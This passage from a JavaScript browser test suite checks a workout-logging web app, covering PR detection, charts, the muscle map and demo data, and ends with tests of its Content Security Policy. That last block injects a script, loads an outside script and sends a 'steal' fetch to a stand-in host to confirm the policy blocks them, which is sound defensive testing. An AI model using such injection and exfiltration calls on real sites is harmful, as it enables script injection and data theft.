    await page.reload(); await page.waitForFunction(() => window.__ironlog && window.__libs && window.__libs.chart);
    await wait(500);
    const tp = await ev(() => { const t = document.getElementById('timer'); const ring = t.querySelector('[data-t="p"]'); return { hidden: t.hidden, ring: ring ? parseFloat(ring.getAttribute('stroke-dasharray')) : null, tv: (t.querySelector('[data-t="v"]') || {}).textContent }; });
    ok(!tp.hidden && /^0:1[345]$/.test(tp.tv || '') && (tp.ring === null || (tp.ring > 15 && tp.ring < 35)), '1. after a reload with 15 s of a 60 s rest left, the timer shows about a quarter left, not a full rest', tp);
    // 12. An assisted set with less help than ever is a weight PR live, with no bodyweight logged.
    const ap = await ev(() => { const L = window.__ironlog; L.state.bodyweights = []; L.state.draft = null;
      const S = (id, d, w) => ({ id, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'assistPullup', rr: [8, 12], sets: [{ w, r: 8, rir: 2, warm: false }] }] });
      L.state.sessions = [S('a', '2026-09-20', -40 * 0.45359237), S('b', '2026-09-27', -40 * 0.45359237)]; L.invalidate();
      const live = L.livePR('assistPullup', { w: -35 * 0.45359237, r: 8, rir: 2, done: true }, '2026-10-03');
      L.state.sessions.push(S('c', '2026-10-01', -35 * 0.45359237)); L.invalidate();
      const saved = L.IDX().prs.filter(p => p.exId === 'assistPullup' && p.date === '2026-10-01').map(p => p.type);
      return { live, saved }; });
    ok(ap.live === 'Weight PR' && ap.saved.join() === 'Weight PR', '12. less help on an assisted lift is a weight PR live and saved, with no bodyweight logged', ap);
    // 6. A weighted pull-up's first added load reads in bodyweight terms, never "0 lb".
    const bw = await ev(() => { const L = window.__ironlog; L.state.bodyweights = [{ id: 'bw', date: '2026-09-01', kg: 80 }];
      const S = (id, d, w) => ({ id, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'pullup', rr: [8, 12], sets: [{ w, r: 8, rir: 2, warm: false }] }] });
      L.state.sessions = [S('a', '2026-09-20', 0), S('b', '2026-09-27', 0)]; L.invalidate();
      L.state.settings.onboarded = true; L.ACT.startFree(); L.ACT.mClose(); const d = L.state.draft; d.ex = [L.newBlock('pullup', { sets: 1, repMin: 6, repMax: 10, rir: 2, rest: 0 })]; d.ex[0].sets[0].w = 5 * 0.45359237; d.ex[0].sets[0].r = 8; d.ex[0].sets[0].rir = 2; L.render(); return true; });
    await page.click('[data-act="sDone"][data-b="0"][data-s="0"]'); await wait(150);
    const bt = await ev(() => document.getElementById('toast').innerText);
    ok(/^Weight PR: Pull-Up/.test(bt) && /Heaviest before BW\b/.test(bt) && !/before 0/.test(bt), '6. a weighted pull-up past bodyweight says heaviest before BW, never 0 lb', bt);
    // 5. A heavier set that did not raise the estimate is no PR (one PR on every screen, r58): no PR mark on the chart, a plain point.
    const tt = await ev(async () => { const L = window.__ironlog; L.state.draft = null;
      const S = (id, d, w, r) => ({ id, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'bench', rr: [8, 12], sets: [{ w, r, rir: 0, warm: false }] }] });
      // 100x10 sets the estimate; 102.5x3 is heavier but a lower estimate in its own band... (band 1-5 has no earlier set, so it is a best there). Use 101x5 after 100x6 in the same band.
      L.state.sessions = [S('a', '2026-09-13', 100, 6), S('b', '2026-09-20', 100, 6), S('c', '2026-09-27', 100.5, 4)]; L.invalidate();
      const p = L.IDX().prs.find(x => x.date === '2026-09-27');
      // Since 3.0 a lift's chart is on its own page.
      L.ui.tab = 'dash'; L.render(); L.ACT.liftOpen({ dataset: { ex: 'bench' } }); await new Promise(r => setTimeout(r, 300));
      const ch = window.Chart.getChart(document.getElementById('chEx')); const i = ch.data.datasets[0].data.length - 1;
      const lab = ch.options.plugins.tooltip.callbacks.afterLabel({ datasetIndex: 0, dataIndex: i });
      return { type: p && p.type, value: p && p.value, big: p && p.big, lab, style: ch.data.datasets[0].pointStyle[i] }; });
    ok(tt.type === 'Weight PR' && tt.value == null && tt.big === false && tt.lab === '' && tt.style === 'circle', '5. a heavier set that did not raise the estimate (Heaviest yet, no PR) has no PR mark or label on the chart', tt);
    // 9. The radar draws at most 200%; the tooltip and the table keep the real share.
    // Obliques, with no target by default, given one as Set a target gives it (since 2.73 a target is the lifter's by its record, not its number).
    const rc = await ev(async () => { const L = window.__ironlog; const b = L.state.settings.bands; b.abs = [1, 26]; b.obliques = [1, 10]; L.state.settings.ownTargets = ['obliques'];
      const out = []; for (let k = 1; k <= 4; k++) { const d = new Date(2026, 9, 3 - 7 * k - 4).toISOString().slice(0, 10); out.push({ id: 'r' + k, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'cableCrunch', rr: [8, 12], sets: Array.from({ length: 10 }, () => ({ w: 50, r: 12, rir: 2, warm: false })) }] }); }
      L.state.sessions = out; L.invalidate(); L.ui.pages = []; L.ui.tab = 'dash'; L.ui.volMode = 'region'; L.ui.folds['dash:volume'] = true; L.render(); await new Promise(r => setTimeout(r, 300));
      const ch = window.Chart.getChart(document.getElementById('chRadar')); const i = ch.data.labels.indexOf('Core'); const ds = ch.data.datasets[0];
      const tip = ch.options.plugins.tooltip.callbacks.label({ dataset: ds, dataIndex: i, formattedValue: String(ds.data[i]) });
      // Since 2.90 the bars under the radar say each muscle's real sets (the region table was cut).
      const row = [...document.querySelectorAll('#view [data-mkey="volume"] .mrow')].find(r => r.children[0] && r.children[0].textContent === 'Abs');
      return { plotted: ds.data[i], max: ch.options.scales.r.max, tip, row: row ? row.textContent.replace(/\s+/g, ' ') : '' }; });
    ok(rc.plotted === 200 && rc.max === 200 && /: 500%$/.test(rc.tip) && /^Abs ?10 \/ 1-26$/.test(rc.row), '9. a region far past a small minimum is drawn at 200% while the tooltip says 500% and the bar its real 10 sets', rc);
    // 13. On an average, a muscle with a minimum and no sets is amber on the map and counted below in the legend and the summary alike.
    const mp = await ev(() => { const L = window.__ironlog; L.state.settings.bands = JSON.parse(JSON.stringify(L.BANDS));
      const out = []; for (let k = 1; k <= 4; k++) { const d = new Date(2026, 9, 3 - 7 * k - 4).toISOString().slice(0, 10); out.push({ id: 'm' + k, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'bench', rr: [8, 12], sets: Array.from({ length: 12 }, () => ({ w: 80, r: 8, rir: 2, warm: false })) }] }); }
      L.state.sessions = out; L.invalidate(); L.ui.tab = 'today'; L.ui.mapSrc = 'avg'; L.ui.folds['today:map'] = true; L.render();
      const card = document.querySelector('#view > [data-mkey="map"]'); const leg = card.querySelector('.bm-legend').innerText.replace(/\s+/g, ' ');
      const lats = [...card.querySelector('.mm[data-m="lats"]').classList].find(c => c.startsWith('st-')); const sub = card.querySelector('.sec-s').innerText;
      const g = k => +(leg.match(new RegExp(k + ' (\\d+)')) || [])[1]; const n = g('Below Target') + g('None'); const on = g('On Target') + g('Above');
      // r42: the summary is "X of Y on target", so the legend must give the same X and the rest as Y - X.
      const sm = sub.match(/^(\d+) of (\d+) on target/) || []; const m = +sm[2] - +sm[1];
      return { leg, lats, sub, n, m, on, x: +sm[1] }; });
    ok(mp.lats === 'st-under' && mp.n > 0 && mp.n === mp.m && mp.on === mp.x && !/so far/.test(mp.sub), '13. untrained lats on an average are amber, and the legend and the summary count the same on target and below', mp);
    // 4. Volume rows: no sets is none whatever the target, on the week; amber on an average with a minimum.
    const vr = await ev(() => { const L = window.__ironlog; L.ui.tab = 'dash'; L.ui.folds['dash:volume'] = true;
      L.ui.volMode = 'avg'; L.render(); const row = n => { const r = [...document.querySelectorAll('#view [data-mkey="volume"] .mrow')].find(x => x.innerText.startsWith(n)); const f = r && r.querySelector('.band > .fill'); return f ? f.className : null; };
      const avgLats = row('Lats');
      L.state.sessions.push({ id: 'thisweek', date: '2026-09-29', dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: 'bench', rr: [8, 12], sets: [{ w: 80, r: 8, rir: 2, warm: false }] }] }); L.invalidate();
      // This week is Today's map since 2.90 (Stats reads whole weeks): an untrained muscle there is none, not below.
      L.ui.tab = 'today'; L.ui.mapSrc = 'week'; L.ui.folds['today:map'] = true; L.render(); const mm = document.querySelector('#view .mm[data-m="lats"]'); const wkLats = mm ? [...mm.classList].find(c => c.startsWith('st-')) : null;
      L.ui.tab = 'dash'; L.state.settings.bands.traps = [0, 16]; L.state.settings.ownTargets = [...(L.state.settings.ownTargets || []), 'traps']; L.render(); const avgTraps = row('Traps');
      return { avgLats, wkLats, avgTraps }; });
    ok(/\bunder\b/.test(vr.avgLats) && /none/.test(vr.wkLats) && /\bnone\b/.test(vr.avgTraps), '4. untrained with a minimum is amber on the average, grey this week on Today\'s map, and grey with a minimum of 0', vr);
    // 11. Choosing Barbell as the plate helper shows Bar for this lift at once.
    const ed = await ev(async () => { const L = window.__ironlog; L.ACT.exEdit({ dataset: { ex: 'cableRow' } }); document.querySelectorAll('#modal details').forEach(d => d.open = true);
      const before = !!document.querySelector('[data-ebind="barRaw"]'); const sel = document.querySelector('[data-ebind="plates"]'); sel.value = 'bar'; sel.dispatchEvent(new Event('change', { bubbles: true }));
      await new Promise(r => setTimeout(r, 50)); document.querySelectorAll('#modal details').forEach(d => d.open = true); const after = !!document.querySelector('[data-ebind="barRaw"]');
      sel.value; const s2 = document.querySelector('[data-ebind="plates"]'); s2.value = 'auto'; s2.dispatchEvent(new Event('change', { bubbles: true })); await new Promise(r => setTimeout(r, 50));
      return { before, after, gone: !document.querySelector('[data-ebind="barRaw"]'), plates: L.ui.modal.e.plates }; });
    ok(!ed.before && ed.after && ed.gone && ed.plates === undefined, '11. the editor shows Bar for This Lift as soon as Barbell is chosen, and hides it again on Automatic', ed);
    await ev(() => window.__ironlog.ACT.mClose());
    // 7. A lift where no 1RM is stated counts toward its muscle's word like any other.
    const lg = await ev(() => { const L = window.__ironlog;
      const days = [-63, -56, -49, -42, -35, -28, -21, -14, -7].map(k => new Date(2026, 9, 3 + k).toISOString().slice(0, 10));
      const S = (id, d, ex, w, r) => ({ id, date: d, dayIdx: 0, dayId: null, dayName: 'A', routineId: '', free: true, notes: '', ex: [{ exId: ex, rr: [8, 12], sets: [{ w, r, rir: 1, warm: false }] }] });
      // Abs: hanging leg raise, the same 12 for nine workouts.
      L.state.sessions = days.flatMap((d, i) => [S('c' + i, d, 'bench', 80 + i * 2.5, 8), S('l' + i, d, 'latPulldown', 60 + i * 2.5, 10), S('q' + i, d, 'hackSquat', 100 + i * 2.5, 8), S('h' + i, d, 'hangingLegRaise', 0, 12)]);
      L.invalidate(); const I = L.IDX(); return { hlr: I.exStats.hangingLegRaise.trend.word, abs: (I.scores.find(s => s.m === 'abs') || {}).word }; });
    ok(lg.hlr === 'flat' && lg.abs === 'flat', '7. a lift with no 1RM stated (hanging leg raise) counts toward its muscle', lg);
    // 14. Log a workout now on the starter says the targets changed.
    ok(!P.errors.length, 'no page errors (review fixes)', P.errors);
    await P.browser.close();
  }
  {
    const P = await open('index.html', { touch: true, clock: '2026-10-03T11:30:00', realStarter: true });
    const { page } = P; const ev = (f, a) => page.evaluate(f, a);
    await ev(() => window.__ironlog.ACT.obFree()); await wait(150);
    const t = await ev(() => { const el = document.getElementById('toast'); return el.hidden ? '' : el.innerText; });
    ok(!/Your routine is/.test(t), '14, since r34.2: Log a Workout Now puts no routine note over the exercise picker (the lifter chose no plan)', t);
    await P.browser.close();
  }
  // 2 and 3. The demo across 21 dates on the six-day routine (where the reviewer found a stall), lb and kg: no stall, nothing under its bar.
  {
    const bad = [];
    for (const unit of ['lb', 'kg']) for (let d = 0; d < 21; d++) {
      const day = new Date(Date.UTC(2026, 9, 1 + d)).toISOString().slice(0, 10);
      const P = await open('index.html', { clock: day + 'T11:30:00', realStarter: true });
      const r = await P.page.evaluate((unit) => { const L = window.__ironlog; const out = []; L.state.settings.unit = unit; const r = L.routineFromTemplate('onemuscle'); L.state.routines = [r]; L.state.activeRoutineId = r.id; L.makeDemo(); L.invalidate();
        const seen = new Set(); for (const s of L.state.sessions) for (const b of s.ex) { if (seen.has(b.exId)) continue; seen.add(b.exId); const e = L.state.exercises.find(x => x.id === b.exId); if (e.equip === 'barbell' && !e.bw && b.sets[0].w < L.exBarKg(e) - 1e-6) out.push(b.exId + ' under the bar'); }
        return out; }, unit);
      if (r.length) bad.push(unit + ' ' + day + ' ' + r.join(', '));
      await P.browser.close();
    }
    // Since 2.90 the demo holds most lifts between steps, as a real log does (NEW-320), so some read stalled.
    ok(!bad.length, '2 and 3. the six-day demo has no load under its bar, on any of 21 dates, lb and kg', bad.slice(0, 5));
  }

  // ---- The Content Security Policy in the installed build.
  {
    const ROOT = path.join(__dirname, '..'); const DIST = path.join(ROOT, 'dist');
    require('./h').build();
    const html = fs.readFileSync(path.join(DIST, 'index.html'), 'utf8');
    const meta = (html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/) || [])[1] || '';
    const inline = scriptHashes(html);
    ok(meta && inline.length >= 3 && inline.every(h => meta.includes(h)), 'the build carries a policy that allows each of its inline scripts by hash', { n: inline.length });
    ok(/script-src 'self' 'sha256-/.test(meta) && !/unsafe-inline[^;]*;\s*style/.test(meta.split('style-src')[0]) && !/unsafe-eval/.test(meta) && /object-src 'none'/.test(meta) && /base-uri 'none'/.test(meta) && !/cdnjs|jsdelivr|unpkg/.test(meta), 'scripts only from this site and those hashes: no unsafe-inline or eval for scripts, no CDNs, no plugins, no base tag', meta.slice(0, 160));
    ok(new RegExp(`connect-src 'self' https://[a-z0-9]+\\.supabase\\.co wss://[a-z0-9]+\\.supabase\\.co ${require('../scripts/config').HIBP_ORIGIN.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')};`).test(meta), 'data can go only to this site, the Supabase project, and the breach check', meta.match(/connect-src[^;]+/));
    ok(html.indexOf('Content-Security-Policy') < html.indexOf('<script'), 'the policy comes before the first script, so it covers every one');
    const prev = (() => { require('./h').build(true); return fs.readFileSync(path.join(ROOT, 'dist-preview', 'index.html'), 'utf8'); })();
    ok(/Content-Security-Policy/.test(prev), 'the preview build has it too');
    // The look-ahead scanner can read the app's script as markup now and then;
    // an image tag written in it was fetched as "${m.shot}" (a stray 404).
    // Every inline script: until r49 this read only the first, the library loader, and never the app's.
    const scripts = inlineScripts(fs.readFileSync(path.join(ROOT, 'index.html'), 'utf8')).map(s => s.text);
    ok(scripts.length >= 2 && scripts.every(t => !/<(img|source|video|audio|iframe)\b/i.test(t)), 'no media tag written literally in the app\'s script (\\x3cimg instead), so nothing is fetched from a template');
    const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.woff2': 'font/woff2', '.png': 'image/png', '.webmanifest': 'application/manifest+json' };
    const server = http.createServer((req, res) => { let p = decodeURIComponent(req.url.split('?')[0]); if (p.endsWith('/')) p += 'index.html'; const f = path.join(DIST, p.replace(/^\/ironlog\//, '/')); if (!f.startsWith(DIST) || !fs.existsSync(f)) { res.writeHead(404); res.end('nf'); return; } res.writeHead(200, { 'Content-Type': TYPES[path.extname(f)] || 'application/octet-stream' }); fs.createReadStream(f).pipe(res); });
    await new Promise(r => server.listen(0, '127.0.0.1', r));
    const base = `http://127.0.0.1:${server.address().port}/ironlog/`;
    const browser = await engine.launch();
    const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });
    await ctx.addInitScript(() => { window.__cspv = []; document.addEventListener('securitypolicyviolation', e => window.__cspv.push(e.violatedDirective + ' ' + e.blockedURI)); });
    const page = await ctx.newPage(); const errors = []; page.on('pageerror', e => errors.push(e.message)); page.on('console', m => { if (m.type() === 'error') errors.push(m.text()); });
    page.on('response', r => { if (r.status() >= 400) errors.push('HTTP ' + r.status() + ' ' + r.url()); });
    await page.goto(base); await page.waitForFunction(() => window.__ironlog && window.__libs && window.__libs.chart && window.__libs.sortable, null, { timeout: 15000 });
    // Use it: demo data, the 3D body (a module import), Stats charts, a session, a backup.
    await page.evaluate(() => { const L = window.__ironlog; L.state.settings.onboarded = true; L.makeDemo(); L.ui.tab = 'today'; L.ui.folds['today:map'] = true; L.render(); });
    await page.evaluate(() => { const b = document.querySelector('[data-act="mapView"][data-v="3d"]'); if (b) b.click(); });
    await page.waitForFunction(() => { const s = window.__ironlog.map3d(); return s.state === 'ready' || s.state === 'fail'; }, null, { timeout: 15000 }).catch(() => {});
    const m3 = await page.evaluate(() => window.__ironlog.map3d().state);
    await page.evaluate(() => { const L = window.__ironlog; L.ui.tab = 'dash'; L.render(); });
    await wait(500);
    await page.evaluate(() => { const L = window.__ironlog; L.ui.tab = 'today'; L.render(); document.querySelector('.hero [data-act="startSession"]').click(); });
    await wait(300);
    const v1 = await page.evaluate(() => window.__cspv.slice());
    ok(m3 === 'ready' && !v1.length && !errors.length, 'the app, the 3D body, charts, and a session run with no policy violation', { m3, v1, errors: errors.slice(0, 3) });
    // What the policy is for: script slipped into the page does not run, and data cannot leave.
    const inj = await page.evaluate(async () => { const s = document.createElement('script'); s.textContent = 'window.__pwned=1'; document.head.appendChild(s); const img = new Image(); img.onerror = () => {}; let sent = true; try { await fetch('https://example.com/steal?x=1', { mode: 'no-cors' }); } catch (e) { sent = false; } const ext = document.createElement('script'); ext.src = 'https://cdn.example.com/x.js'; document.head.appendChild(ext); await new Promise(r => setTimeout(r, 300)); return { pwned: window.__pwned === 1, sent, v: window.__cspv.slice() }; });
    ok(!inj.pwned && !inj.sent && inj.v.some(x => /^script-src/.test(x)) && inj.v.some(x => /^connect-src/.test(x)), 'an injected inline script does not run, an outside script does not load, and a fetch to another site is refused', inj);
    await browser.close(); server.close();
  }

  console.log(fails.length ? `FAILURES ${fails.length}` : 'ALL PASS');
  process.exit(fails.length ? 1 : 0);
})().catch(e => { console.log('FAIL crash', e && e.stack || e); process.exit(1); });
